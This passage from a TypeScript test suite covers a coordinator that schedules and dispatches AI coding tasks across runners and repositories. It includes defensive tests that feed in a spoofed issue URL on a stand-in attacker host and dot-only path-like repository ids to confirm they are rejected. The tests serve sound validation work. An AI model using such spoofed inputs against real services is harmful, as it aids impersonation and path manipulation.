          const thirdTick = await coordinator.triggerEligibleAutonomousTasks(pools);
          assert.equal(thirdTick.length, 1);
          assert.equal(thirdTick[0]?.originId, second.id);
          assert.equal(coordinator.queue.getBacklogTask(second.id)?.status, 'dispatched');
          assert.equal(coordinator.queue.getBacklogTask(second.id)?.attemptCount, 1);
        }
      );
    });

    it('gates the backlog tier on the configured floor while the global safety floor still wins', async () => {
      const cases: Array<{
        label: string;
        overrides: Record<string, number>;
        expected: number;
      }> = [
        {
          label: 'an override above the live headroom blocks the spawn',
          overrides: { backlogMinHeadroomPercent: 60 },
          expected: 0,
        },
        {
          label: 'an override at the live headroom allows the spawn',
          overrides: { backlogMinHeadroomPercent: 40 },
          expected: 1,
        },
        {
          label: 'a higher global floor blocks a lower backlog override',
          overrides: { backlogMinHeadroomPercent: 20, minDispatchHeadroomPercent: 55 },
          expected: 0,
        },
      ];

      for (const testCase of cases) {
        const { dir, cleanup } = makeTempDir('coord_backlog_headroom_');
        const db = new AppDatabase(path.join(dir, 'test.db'));

        try {
          const configStore = new ConfigStore(db, backlogConfig(dir));
          for (const [key, value] of Object.entries(testCase.overrides)) {
            configStore.setOverride(key, value);
          }
          const coordinator = new Coordinator({ configStore });
          const origin = createOrigin(coordinator, 'Headroom item');

          const spawned = await coordinator.triggerEligibleAutonomousTasks(hydrogenPools(0.5));
          assert.equal(spawned.length, testCase.expected, testCase.label);

          const row = coordinator.queue.getBacklogTask(origin.id);
          assert.equal(
            row?.status,
            testCase.expected === 1 ? 'dispatched' : 'pending',
            testCase.label
          );
          assert.equal(row?.attemptCount, testCase.expected, testCase.label);
          assert.equal(coordinator.queue.countActiveBacklogTasks(), testCase.expected);
        } finally {
          db.close();
          cleanup();
        }
      }
    });

    it('leaves a spawned backlog task immediately claimable outside any pre-reset window', async () => {
      return withCoordinator(
        'coord_backlog_claim_',
        (dir) => backlogConfig(dir),
        async ({ coordinator }) => {
          createOrigin(coordinator, 'Claimable backlog item');

          const spawned = await coordinator.triggerEligibleAutonomousTasks(hydrogenPools(0.8));
          assert.equal(spawned.length, 1);
          assert.equal(spawned[0]?.scheduleMode, 'immediate');

          // The pool resets 100h away, yet an immediate backlog task must not wait for a burn window.
          const claimed = await coordinator.pollForTask({
            runnerId: 'runner-backlog',
            timeoutMs: 0,
          });
          assert.ok(claimed, 'a queued backlog task must be claimable');
          assert.equal(claimed?.id, spawned[0].id);
          assert.equal(claimed?.tier, 'backlog');
          assert.equal(claimed?.scheduleMode, 'immediate');
          assert.equal(claimed?.status, 'claimed');
          assert.equal(claimed?.runnerId, 'runner-backlog');
        }
      );
    });

    it('settles an unclaimed expired backlog run back to pending without burning a retry', async () => {
      return withCoordinator(
        'coord_backlog_expiry_',
        (dir) => backlogConfig(dir),
        async ({ db, coordinator }) => {
          const pools = hydrogenPools(0.8);
          const origin = createOrigin(coordinator, 'Expiring backlog item');
          const pastIso = new Date(Date.now() - 60_000).toISOString();

          const spawned = await coordinator.triggerEligibleAutonomousTasks(pools);
          assert.equal(spawned.length, 1);
          assert.equal(coordinator.queue.getBacklogTask(origin.id)?.attemptCount, 1);

          db.getRawDb()
            .prepare('UPDATE swarm_tasks SET expires_at = ? WHERE id = ?')
            .run(pastIso, spawned[0]!.id);
          coordinator.reapStaleClaims();

          const aborted = coordinator.queue.getTask(spawned[0]!.id);
          assert.equal(aborted?.status, 'aborted');
          assert.match(aborted?.error ?? '', /queue window/);
          assert.doesNotMatch(aborted?.error ?? '', /weekly/i);

          const settled = coordinator.queue.getBacklogTask(origin.id);
          assert.equal(settled?.status, 'pending');
          assert.equal(settled?.attemptCount, 0);
          assert.equal(settled?.swarmTaskId, undefined);
          assert.equal(coordinator.queue.getNextEligibleBacklogTask()?.id, origin.id);

          const respawned = await coordinator.triggerEligibleAutonomousTasks(pools);
          assert.equal(respawned.length, 1);
          assert.equal(respawned[0]?.originId, origin.id);
          assert.equal(coordinator.queue.getBacklogTask(origin.id)?.attemptCount, 1);

          db.getRawDb()
            .prepare('UPDATE swarm_tasks SET expires_at = ? WHERE id = ?')
            .run(pastIso, respawned[0].id);
          const claimed = await coordinator.pollForTask({
            runnerId: 'runner-backlog',
            timeoutMs: 0,
          });
          assert.equal(claimed, null);

          const lazilyAborted = coordinator.queue.getTask(respawned[0].id);
          assert.equal(lazilyAborted?.status, 'aborted');
          assert.match(lazilyAborted?.error ?? '', /queue window/);
          assert.doesNotMatch(lazilyAborted?.error ?? '', /weekly/i);

          const resettled = coordinator.queue.getBacklogTask(origin.id);
          assert.equal(resettled?.status, 'pending');
          assert.equal(resettled?.attemptCount, 0);
          assert.equal(resettled?.swarmTaskId, undefined);
          assert.equal(coordinator.queue.getNextEligibleBacklogTask()?.id, origin.id);
        }
      );
    });

    it('never parks an exhausted backlog item back in pending where the scheduler cannot see it', async () => {
      return withCoordinator(
        'coord_backlog_exhausted_',
        (dir) => backlogConfig(dir),
        async ({ db, coordinator }) => {
          coordinator.onQuotaUpdated(hydrogenPools(0.8));
          const pastIso = new Date(Date.now() - 60_000).toISOString();
          const settledRow = (id: string) => {
            const row = coordinator.queue.getBacklogTask(id)!;
            assert.ok(
              !(row.status === 'pending' && row.attemptCount >= row.maxAttempts),
              `${row.title} is parked pending at ${row.attemptCount}/${row.maxAttempts}`
            );
            return row;
          };

          const spent = createOrigin(coordinator, 'Spent backlog item');
          coordinator.queue.updateBacklogTask(spent.id, { status: 'failed', attemptCount: 2 });
          assert.equal(coordinator.queue.getBacklogTask(spent.id)?.maxAttempts, 2);

          const refused = await coordinator.dispatch({
            repositoryId: 'agylity',
            prompt: 'Retry the spent item',
            title: spent.title,
            tier: 'backlog',
            originId: spent.id,
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
            scheduleMode: 'immediate',
          });
          assert.equal(refused.success, false);
          assert.equal(refused.code, 'ORIGIN_NOT_DISPATCHABLE');
          const stillSpent = settledRow(spent.id);
          assert.equal(stillSpent.status, 'failed');
          assert.equal(stillSpent.attemptCount, 2);
          assert.equal(coordinator.queue.getNextEligibleBacklogTask(), undefined);

          const stackedOrigin = createOrigin(coordinator, 'Stacked backlog item');
          coordinator.queue.updateBacklogTask(stackedOrigin.id, {
            status: 'dispatched',
            attemptCount: 2,
          });
          const stacked = await coordinator.dispatch({
            repositoryId: 'agylity',
            prompt: 'Stack behind the last attempt',
            title: stackedOrigin.title,
            tier: 'backlog',
            originId: stackedOrigin.id,
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
            scheduleMode: 'immediate',
          });
          assert.equal(stacked.success, true);
          assert.equal(coordinator.queue.getBacklogTask(stackedOrigin.id)?.attemptCount, 2);

          db.getRawDb()
            .prepare('UPDATE swarm_tasks SET expires_at = ? WHERE id = ?')
            .run(pastIso, stacked.taskId!);
          const reaped = coordinator.queue.reapExpiredQueuedTasks(Date.now());
          assert.deepEqual(
            reaped.map((task) => task.id),
            [stacked.taskId]
          );

          const settled = settledRow(stackedOrigin.id);
          assert.equal(settled.status, 'failed');
          assert.equal(settled.attemptCount, 2);
          assert.equal(settled.swarmTaskId, undefined);
          assert.match(settled.lastError ?? '', /queue window/);

          const cancelledOrigin = createOrigin(coordinator, 'Cancelled stacked item');
          const firstRun = await coordinator.dispatch({
            repositoryId: 'agylity',
            prompt: 'First attempt of the cancelled item',
            title: cancelledOrigin.title,
            tier: 'backlog',
            originId: cancelledOrigin.id,
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
            scheduleMode: 'immediate',
          });
          assert.equal(firstRun.success, true);
          const firstClaim = await coordinator.pollForTask({
            runnerId: 'runner-cancel-1',
            timeoutMs: 0,
          });
          assert.equal(firstClaim?.id, firstRun.taskId);
          await coordinator.reportTaskStatus(firstRun.taskId!, {
            status: 'failed',
            runnerId: 'runner-cancel-1',
            error: 'First attempt failed',
          });
          const afterFirst = settledRow(cancelledOrigin.id);
          assert.equal(afterFirst.status, 'pending');
          assert.equal(afterFirst.attemptCount, 1);

          const secondRun = await coordinator.dispatch({
            repositoryId: 'agylity',
            prompt: 'Second attempt of the cancelled item',
            title: cancelledOrigin.title,
            tier: 'backlog',
            originId: cancelledOrigin.id,
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
            scheduleMode: 'immediate',
          });
          assert.equal(secondRun.success, true);
          assert.equal(coordinator.queue.getBacklogTask(cancelledOrigin.id)?.attemptCount, 2);

          const secondClaim = await coordinator.pollForTask({
            runnerId: 'runner-cancel-2',
            timeoutMs: 0,
          });
          assert.equal(secondClaim?.id, secondRun.taskId);

          const thirdRun = await coordinator.dispatch({
            repositoryId: 'agylity',
            prompt: 'Stacked behind the second attempt',
            title: cancelledOrigin.title,
            tier: 'backlog',
            originId: cancelledOrigin.id,
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
            scheduleMode: 'immediate',
          });
          assert.equal(thirdRun.success, true);
          assert.equal(coordinator.queue.getBacklogTask(cancelledOrigin.id)?.attemptCount, 2);

          await coordinator.reportTaskStatus(secondRun.taskId!, {
            status: 'failed',
            runnerId: 'runner-cancel-2',
            error: 'Second attempt failed',
          });
          const midStack = settledRow(cancelledOrigin.id);
          assert.equal(midStack.status, 'dispatched');
          assert.equal(midStack.attemptCount, 2);

          const thirdClaim = await coordinator.pollForTask({
            runnerId: 'runner-cancel-3',
            timeoutMs: 0,
          });
          assert.equal(thirdClaim?.id, thirdRun.taskId);
          await coordinator.cancelTask(thirdRun.taskId!);

          const settledCancel = settledRow(cancelledOrigin.id);
          assert.equal(settledCancel.status, 'failed');
          assert.equal(settledCancel.attemptCount, 2);
          assert.equal(settledCancel.swarmTaskId, undefined);
          assert.match(settledCancel.lastError ?? '', /aborted/i);
          assert.equal(coordinator.queue.getNextEligibleBacklogTask(), undefined);
        }
      );
    });

    it('capOutput drops a surrogate pair straddling the truncation boundary and reports the dropped characters', () => {
      assert.equal(capOutput('hello', 5), 'hello');

      const hasLoneSurrogate = (s: string): boolean =>
        /[\uD800-\uDBFF](?![\uDC00-\uDFFF])|(?<![\uD800-\uDBFF])[\uDC00-\uDFFF]/.test(s);

      // 5 prefix chars + 2-unit emoji + 4 suffix chars = 11 UTF-16 units; cap=5 lands on the low surrogate.
      const sample = `${'a'.repeat(5)}🚀${'b'.repeat(4)}`;
      const truncated = capOutput(sample, 5);
      assert.equal(truncated, `[truncated 7 characters]\n${'b'.repeat(4)}`);
      assert.equal(hasLoneSurrogate(truncated), false);

      const { dir, cleanup } = makeTempDir('coord_cap_output_');
      const db = new AppDatabase(path.join(dir, 'test.db'));
      try {
        const queue = new TaskQueue(db);
        const task = queue.enqueue({
          prompt: 'Large output task',
          repositoryName: 'agylity',
          scheduleMode: 'immediate',
          cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
        });
        queue.claimNext({ runnerId: 'runner-cap' });

        const oversized = `${'x'.repeat(5)}🚀${'y'.repeat(OUTPUT_CAP - 1)}`;
        const result = queue.updateTaskStatus(task.id, {
          status: 'completed',
          runnerId: 'runner-cap',
          output: oversized,
        });
        assert.equal(result?.applied, true);
        const stored = result?.task?.output ?? '';
        assert.ok(stored.startsWith(`[truncated 7 characters]\n${'y'.repeat(OUTPUT_CAP - 1)}`));
        assert.equal(stored.length, `[truncated 7 characters]\n`.length + OUTPUT_CAP - 1);
        assert.equal(hasLoneSurrogate(stored), false);
      } finally {
        db.close();
        cleanup();
      }
    });

    it('wakes a long-polling runner immediately when an active routine run finishes', async () => {
      return withCoordinator(
        'coord_routine_wake_',
        (dir) => backlogConfig(dir),
        async ({ coordinator }) => {
          const pools = hydrogenPools(0.8);
          coordinator.onQuotaUpdated(pools);

          const rt = coordinator.queue.createRoutineTask({
            title: 'Bug hunt',
            prompt: 'Find a real bug and open a PR',
            repositoryId: 'test-repo',
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'high' }],
            enabled: true,
          });

          const run1 = await coordinator.dispatch({
            repositoryId: rt.repositoryId,
            repositoryName: rt.repositoryId,
            prompt: rt.prompt,
            title: rt.title,
            tier: 'routine',
            originId: rt.id,
            originNumber: rt.taskNumber,
            originTitle: rt.title,
            cascade: rt.cascade,
            scheduleMode: 'immediate',
            requestedBy: `routine:${rt.id}`,
          });
          const run2 = await coordinator.dispatch({
            repositoryId: rt.repositoryId,
            prompt: 'Queued behind the routine',
            tier: 'immediate',
            cascade: rt.cascade,
            scheduleMode: 'immediate',
          });
          assert.equal(run1.success, true);
          assert.equal(run2.success, true);

          const claimed1 = await coordinator.pollForTask({
            runnerId: 'runner-1',
            timeoutMs: 0,
          });
          assert.equal(claimed1?.id, run1.taskId);

          const controller = new AbortController();
          const startedAt = Date.now();
          const pollPromise = coordinator.pollForTask(
            {
              runnerId: 'runner-2',
              timeoutMs: 5000,
            },
            controller.signal
          );

          await coordinator.reportTaskStatus(run1.taskId!, {
            status: 'completed',
            runnerId: 'runner-1',
            durationMs: 250,
          });

          const claimed2 = await pollPromise;
          controller.abort();

          assert.equal(claimed2?.id, run2.taskId);
          assert.ok(
            Date.now() - startedAt < 2000,
            'runner-2 should wake before the 5s poll timeout'
          );
        }
      );
    });

    it('honors backlogConcurrency modes (per_repo, single, per_runner) across multiple online runners', async () => {
      return withTempDir('coord_backlog_concurrency_', async (dir) => {
        const db = new AppDatabase(path.join(dir, 'test.db'));

        try {
          const baseCfg = backlogConfig(dir);
          const configStore = new ConfigStore(db, {
            ...baseCfg,
            repositories: [
              ...baseCfg.repositories,
              {
                id: 'repo-b',
                name: 'Repo B',
                path: path.join(dir, 'repo-b'),
                cloneUrl: 'https://example.invalid/repo-b.git',
                defaultBranch: 'main',
              },
            ],
          });
          const coordinator = new Coordinator({ configStore });
          const pools = hydrogenPools(0.8);

          for (const id of ['runner-1', 'runner-2', 'runner-3']) {
            coordinator.queue.runners.registerRunnerHeartbeat({
              runnerId: id,
              name: id,
              labels: [],
              repositories: [],
              status: 'idle',
            });
          }

          const addItem = (repositoryId: string, title: string) =>
            coordinator.queue.createBacklogTask({
              title,
              prompt: `Prompt for ${title}`,
              repositoryId,
              cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
            });

          const a1 = addItem('agylity', 'Repo A #1');
          const a2 = addItem('agylity', 'Repo A #2');
          const b1 = addItem('repo-b', 'Repo B #1');

          const perRepoSpawned = await coordinator.triggerEligibleAutonomousTasks(pools);
          assert.equal(perRepoSpawned.length, 2);
          assert.deepEqual(
            perRepoSpawned.map((t) => t.originId),
            [a1.id, b1.id]
          );
          assert.equal(coordinator.queue.getBacklogTask(a2.id)?.status, 'pending');

          configStore.setOverride('backlogConcurrency', 'per_runner');
          const perRunnerSpawned = await coordinator.triggerEligibleAutonomousTasks(pools);
          assert.equal(perRunnerSpawned.length, 1);
          assert.equal(perRunnerSpawned[0]?.originId, a2.id);

          for (const task of [...perRepoSpawned, ...perRunnerSpawned]) {
            await coordinator.reportTaskStatus(task.id, { status: 'completed', durationMs: 100 });
          }
          const s1 = addItem('agylity', 'Single A');
          const s2 = addItem('repo-b', 'Single B');

          configStore.setOverride('backlogConcurrency', 'single');
          const singleSpawned = await coordinator.triggerEligibleAutonomousTasks(pools);
          assert.equal(singleSpawned.length, 1);
          assert.equal(singleSpawned[0]?.originId, s1.id);
          assert.equal(coordinator.queue.getBacklogTask(s2.id)?.status, 'pending');
        } finally {
          db.close();
        }
      });
    });

    it('logs why a backlog candidate is held back by the concurrency slot', async () => {
      return withTempDir('coord_backlog_slot_log_', async (dir) => {
        const db = new AppDatabase(path.join(dir, 'test.db'));

        try {
          const configStore = new ConfigStore(db, {
            ...backlogConfig(dir),
            backlogConcurrency: 'single',
          });
          const memory = createMemorySink();
          const coordinator = new Coordinator({
            configStore,
            logger: createLogger({ minLevel: 'debug', sinks: [memory.sink] }),
          });
          createOrigin(coordinator, 'Slot A');
          createOrigin(coordinator, 'Slot B');

          const spawned = await coordinator.triggerEligibleAutonomousTasks(hydrogenPools(0.8));

          assert.equal(spawned.length, 1);
          assert.ok(
            memory.records.some(
              (record) =>
                record.level === 'debug' && record.formatted.includes('fill the 1-slot limit')
            ),
            'a candidate held back by the concurrency limit must say so at debug level'
          );
        } finally {
          db.close();
        }
      });
    });

    it('propagates originIssueNumber during autonomous backlog dispatch', async () => {
      return withCoordinator(
        'coord_auto_issue_num_',
        (dir) => backlogConfig(dir),
        async ({ coordinator }) => {
          const backlog = coordinator.queue.createBacklogTask({
            title: 'Fix issue #42',
            prompt: 'Resolve GitHub issue 42',
            repositoryId: 'agylity',
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
            githubIssueNumber: 42,
            githubIssueUrl: 'https://github.com/OtterBoops/agylity/issues/42',
          });

          const spawned = await coordinator.triggerEligibleAutonomousTasks(hydrogenPools(0.8));
          assert.equal(spawned.length, 1);
          assert.equal(spawned[0]?.originId, backlog.id);
          assert.equal(spawned[0]?.originIssueNumber, 42);
        }
      );
    });

    it('stores the canonical repository id when an autonomous backlog item targets a repo by name', async () => {
      return withCoordinator(
        'coord_auto_canonical_repo_',
        (dir) => ({
          ...backlogConfig(dir),
          repositories: [
            {
              id: 'canonical-id',
              name: 'Owner/Repo',
              path: dir,
              cloneUrl: 'https://example.invalid/owner-repo.git',
              defaultBranch: 'main',
            },
          ],
        }),
        async ({ coordinator }) => {
          const backlog = coordinator.queue.createBacklogTask({
            title: 'Canonical repo target',
            prompt: 'Run on the repo named by its configured alias',
            repositoryId: 'Owner/Repo',
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
          });

          const spawned = await coordinator.triggerEligibleAutonomousTasks(hydrogenPools(0.8));
          assert.equal(spawned.length, 1);
          assert.equal(spawned[0]?.originId, backlog.id);
          assert.equal(spawned[0]?.repositoryId, 'canonical-id');
          assert.equal(spawned[0]?.repositoryName, 'Owner/Repo');
        }
      );
    });

    it('rejects dot-only unconfigured repositoryId in dispatch and autonomous backlog targeting', async () => {
      return withCoordinator(
        'coord_dot_repo_id_',
        (dir) => backlogConfig(dir),
        async ({ coordinator }) => {
          const pools = hydrogenPools(0.8);
          coordinator.onQuotaUpdated(pools);

          for (const badId of ['..', '...']) {
            const res = await coordinator.dispatch({
              repositoryId: badId,
              prompt: 'Should be rejected',
              cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
            });
            assert.equal(res.success, false);
            assert.match(res.error ?? '', /configured repository or a plain slug/);
          }

          // Autonomous backlog dispatch must skip dot-only unconfigured repositoryIds rather than spawning a task with repositoryPath '/repos/'.
          const badBacklog = coordinator.queue.createBacklogTask({
            title: 'Dot-only repo',
            prompt: 'Should not spawn',
            repositoryId: '...',
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
          });
          const goodBacklog = coordinator.queue.createBacklogTask({
            title: 'Valid repo',
            prompt: 'Should still spawn',
            repositoryId: 'agylity',
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
          });

          const spawned = await coordinator.triggerEligibleAutonomousTasks(pools);
          assert.equal(spawned.length, 1);
          assert.equal(spawned[0]?.originId, goodBacklog.id);
          assert.equal(coordinator.queue.getBacklogTask(badBacklog.id)?.status, 'pending');
        }
      );
    });

    it('rejects queued -> executing and queued -> claimed atomically in SQL regardless of runnerId', () => {
      return withCoordinator(
        'coord_queued_guard_',
        (dir) => backlogConfig(dir),
        ({ dir, coordinator }) => {
          const task = coordinator.queue.enqueue({
            repositoryId: 'agylity',
            repositoryName: 'agylity',
            repositoryPath: dir,
            prompt: 'Stay queued',
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
          });

          assert.equal(
            coordinator.queue.updateTaskStatus(task.id, { status: 'executing' })?.applied,
            false
          );
          assert.equal(
            coordinator.queue.updateTaskStatus(task.id, { status: 'claimed' })?.applied,
            false
          );

          // Simulate a TOCTOU race where getTask returns a stale 'claimed' snapshot while the DB row is still 'queued': the SQL WHERE clause itself must reject both transitions.
          const origGetTask = coordinator.queue.getTask.bind(coordinator.queue);
          let spoofOnce = true;
          coordinator.queue.getTask = (id: string) => {
            const found = origGetTask(id);
            if (spoofOnce && found && id === task.id) {
              spoofOnce = false;
              return { ...found, status: 'claimed', runnerId: 'runner-1' };
            }
            return found;
          };
          assert.equal(
            coordinator.queue.updateTaskStatus(task.id, { status: 'executing' })?.applied,
            false
          );
          assert.equal(origGetTask(task.id)?.status, 'queued');

          spoofOnce = true;
          assert.equal(
            coordinator.queue.updateTaskStatus(task.id, { status: 'claimed' })?.applied,
            false
          );
          assert.equal(origGetTask(task.id)?.status, 'queued');
        }
      );
    });

    it('only extracts GitHub issue repo slug from anchored github.com issue URLs', async () => {
      return withTempDir('coord_issue_url_anchor_', async (dir) => {
        const db = new AppDatabase(path.join(dir, 'test.db'));

        try {
          const removedSlugs: string[] = [];
          const removerLoggers: unknown[] = [];
          const configStore = new ConfigStore(db, {
            ...backlogConfig(dir),
            repositories: [
              {
                id: 'local-only',
                name: 'Local Only',
                path: dir,
                defaultBranch: 'main',
              },
            ],
          });
          const coordinator = new Coordinator({
            configStore,
            issueLabelRemover: async (params) => {
              removedSlugs.push(`${params.repoSlug}#${params.issueNumber}`);
              removerLoggers.push(params.logger);
              return 'rest';
            },
          });

          const spoofed = coordinator.queue.createBacklogTask({
            title: 'Spoofed URL',
            prompt: 'Spoofed issue URL',
            repositoryId: 'local-only',
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
            githubIssueNumber: 7,
            githubIssueUrl: 'https://evil.example/github.com/attacker/repo/issues/7',
          });
          const valid = coordinator.queue.createBacklogTask({
            title: 'Valid URL',
            prompt: 'Real GitHub issue URL',
            repositoryId: 'local-only',
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
            githubIssueNumber: 8,
            githubIssueUrl: 'https://github.com/OtterBoops/agylity/issues/8',
          });

          const spoofedTask = coordinator.queue.spawnBacklogTask(
            {
              repositoryId: 'local-only',
              repositoryName: 'Local Only',
              repositoryPath: dir,
              prompt: spoofed.prompt,
              tier: 'backlog',
              originId: spoofed.id,
              cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
            },
            { id: spoofed.id, attemptCount: 1 }
          );
          await coordinator.reportTaskStatus(spoofedTask.id, {
            status: 'completed',
            prUrl: 'https://github.com/OtterBoops/agylity/pull/101',
          });

          const validTask = coordinator.queue.spawnBacklogTask(
            {
              repositoryId: 'local-only',
              repositoryName: 'Local Only',
              repositoryPath: dir,
              prompt: valid.prompt,
              tier: 'backlog',
              originId: valid.id,
              cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
            },
            { id: valid.id, attemptCount: 1 }
          );
          await coordinator.reportTaskStatus(validTask.id, {
            status: 'completed',
            prUrl: 'https://github.com/OtterBoops/agylity/pull/102',
          });

          assert.deepEqual(removedSlugs, ['OtterBoops/agylity#8']);
          assert.equal(removerLoggers.length, 1);
          assert.equal(typeof (removerLoggers[0] as Logger | undefined)?.warn, 'function');
        } finally {
          db.close();
        }
      });
    });
  });

  describe('15. Multi-Repository Routine Scheduling', () => {
    const multiRepoFixture = () => {
      const { dir, cleanup } = makeTempDir('orch_routine_multi_repo_');
      const db = new AppDatabase(path.join(dir, 'test.db'));
      const configStore = new ConfigStore(db, {
        coordinatorEnabled: true,
        defaultDispatchModel: 'claude-sonnet-5-5',
        poolGroupPolicies: {
          claude: { alertsEnabled: true, dispatchEnabled: true },
          gemini: { alertsEnabled: true, dispatchEnabled: true },
        },
        repositories: [
          { id: 'repo-a', name: 'OtterBoops/repo-a', path: dir, defaultBranch: 'main' },
          { id: 'repo-b', name: 'OtterBoops/repo-b', path: dir, defaultBranch: 'main' },
          { id: 'repo-c', name: 'OtterBoops/repo-c', path: dir, defaultBranch: 'main' },
        ],
      });
      return { db, cleanup, coordinator: new Coordinator({ configStore }) };
    };

    // A live deadline: the spawned runs expire with their reset window, so a claim would reap a past-dated fixture before the concurrency case could exercise it.
    const liveResetTime = (): string => new Date(Date.now() + 10 * 3600_000).toISOString();

    const liveSnapshot = (resetTime: string): QuotaSnapshot => ({
      poolId: 'claude',
      poolGroup: 'claude',
      displayName: 'claude models',
      remainingFraction: 0.5,
      resetTime,
      hoursUntilReset: 10,
      models: ['Claude Sonnet'],
    });

    it('spawns a first_only routine on its first repository only', async () => {
      const { db, cleanup, coordinator } = multiRepoFixture();
      try {
        const rt = coordinator.queue.createRoutineTask({
          title: 'First Only',
          prompt: 'Sweep the first repository',
          repositoryIds: ['repo-a', 'repo-b'],
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
          triggerBeforeResetHours: 12,
        });

        const spawned = await coordinator.triggerEligibleRoutines([liveSnapshot(liveResetTime())]);

        assert.equal(spawned.length, 1);
        assert.equal(spawned[0]!.repositoryId, 'repo-a');
        assert.equal(spawned[0]!.originId, rt.id);
        const stored = coordinator.queue.getRoutineTask(rt.id)!;
        assert.equal(stored.repoStrategy, 'first_only');
        assert.equal(stored.repoCursor, 0);
        assert.deepEqual(stored.repositoryIds, ['repo-a', 'repo-b']);
      } finally {
        db.close();
        cleanup();
      }
    });

    it('rotates a round_robin routine across repositories between runs in one reset cycle', async () => {
      const { db, cleanup, coordinator } = multiRepoFixture();
      try {
        const resetTime = liveResetTime();
        const snapshots = [liveSnapshot(resetTime)];
        const rt = coordinator.queue.createRoutineTask({
          title: 'Round Robin',
          prompt: 'Rotate across repositories',
          repositoryIds: ['repo-a', 'repo-b'],
          repoStrategy: 'round_robin',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
          triggerBeforeResetHours: 12,
        });

        const first = await coordinator.triggerEligibleRoutines(snapshots);
        assert.equal(first.length, 1);
        assert.equal(first[0]!.repositoryId, 'repo-a');
        assert.equal(coordinator.queue.getRoutineTask(rt.id)!.repoCursor, 1);

        await coordinator.reportTaskStatus(first[0]!.id, { status: 'completed' });

        const second = await coordinator.triggerEligibleRoutines(snapshots);
        assert.equal(second.length, 1);
        assert.equal(second[0]!.repositoryId, 'repo-b');
        assert.equal(second[0]!.originId, rt.id);
        assert.equal(coordinator.queue.getRoutineTask(rt.id)!.repoCursor, 2);
      } finally {
        db.close();
        cleanup();
      }
    });

    it('fans a parallel routine out to every repository and holds the next tick until they settle', async () => {
      const { db, cleanup, coordinator } = multiRepoFixture();
      try {
        const snapshots = [liveSnapshot(liveResetTime())];
        const rt = coordinator.queue.createRoutineTask({
          title: 'Parallel',
          prompt: 'Sweep every repository',
          repositoryIds: ['repo-a', 'repo-b'],
          repoStrategy: 'parallel',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
          triggerBeforeResetHours: 12,
        });

        const spawned = await coordinator.triggerEligibleRoutines(snapshots);
        assert.equal(spawned.length, 2);
        assert.equal(
          spawned.every((task) => task.originId === rt.id),
          true
        );
        assert.deepEqual(
          spawned.map((task) => task.repositoryId),
          ['repo-a', 'repo-b']
        );
        assert.equal(new Set(spawned.map((task) => task.id)).size, 2);

        assert.equal((await coordinator.triggerEligibleRoutines(snapshots)).length, 0);
      } finally {
        db.close();
        cleanup();
      }
    });

    it('claims parallel runs concurrently while stacked runs on one repository wait their turn', async () => {
      const { db, cleanup, coordinator } = multiRepoFixture();
      try {
        const rt = coordinator.queue.createRoutineTask({
          title: 'Parallel Claims',
          prompt: 'Claim both repositories at once',
          repositoryIds: ['repo-a', 'repo-b'],
          repoStrategy: 'parallel',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
          triggerBeforeResetHours: 12,
        });

        const spawned = await coordinator.triggerEligibleRoutines([liveSnapshot(liveResetTime())]);
        assert.equal(spawned.length, 2);

        const claimed1 = coordinator.queue.claimNext({ runnerId: 'runner-1' });
        const claimed2 = coordinator.queue.claimNext({ runnerId: 'runner-2' });
        assert.ok(claimed1, 'runner 1 must claim one of the parallel runs');
        assert.ok(claimed2, 'runner 2 must claim the other parallel run');
        assert.notEqual(claimed1.id, claimed2.id);
        assert.deepEqual([claimed1.repositoryId, claimed2.repositoryId].sort(), [
          'repo-a',
          'repo-b',
        ]);

        const stacked = coordinator.queue.enqueue({
          repositoryId: claimed1.repositoryId,
          repositoryName: claimed1.repositoryName,
          tier: 'routine',
          originId: rt.id,
          prompt: 'Stacked run on the busy repository',
          scheduleMode: 'immediate',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
        });

        assert.equal(coordinator.queue.claimNext({ runnerId: 'runner-3' }), null);
        assert.equal(coordinator.queue.getTask(stacked.id)?.status, 'queued');
      } finally {
        db.close();
        cleanup();
      }
    });

    it('re-checks the target repository immediately before each manual routine dispatch', async () => {
      const { db, cleanup, coordinator } = multiRepoFixture();
      try {
        const rt = coordinator.queue.createRoutineTask({
          title: 'Manual Multi Repo',
          prompt: 'Run across both repositories',
          repositoryIds: ['repo-a', 'repo-b'],
          repoStrategy: 'parallel',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
          triggerBeforeResetHours: 12,
          enabled: false,
        });
        coordinator.onQuotaUpdated([liveSnapshot(liveResetTime())]);

        const originalDispatch = coordinator.dispatch.bind(coordinator);
        const dispatchedRepos: string[] = [];
        coordinator.dispatch = async (req) => {
          dispatchedRepos.push(req.repositoryId);
          const result = await originalDispatch(req);
          if (req.repositoryId === 'repo-a') {
            coordinator.queue.enqueue({
              repositoryId: 'repo-b',
              repositoryName: 'OtterBoops/repo-b',
              tier: 'routine',
              originId: rt.id,
              prompt: 'Became active during the first dispatch',
              scheduleMode: 'immediate',
              cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
            });
          }
          return result;
        };

        const response = await coordinator.triggerRoutineRun(rt);
        assert.equal(response.success, true);
        assert.deepEqual(dispatchedRepos, ['repo-a']);
        const repoBTasks = coordinator.queue
          .listTasks({ limit: 20 })
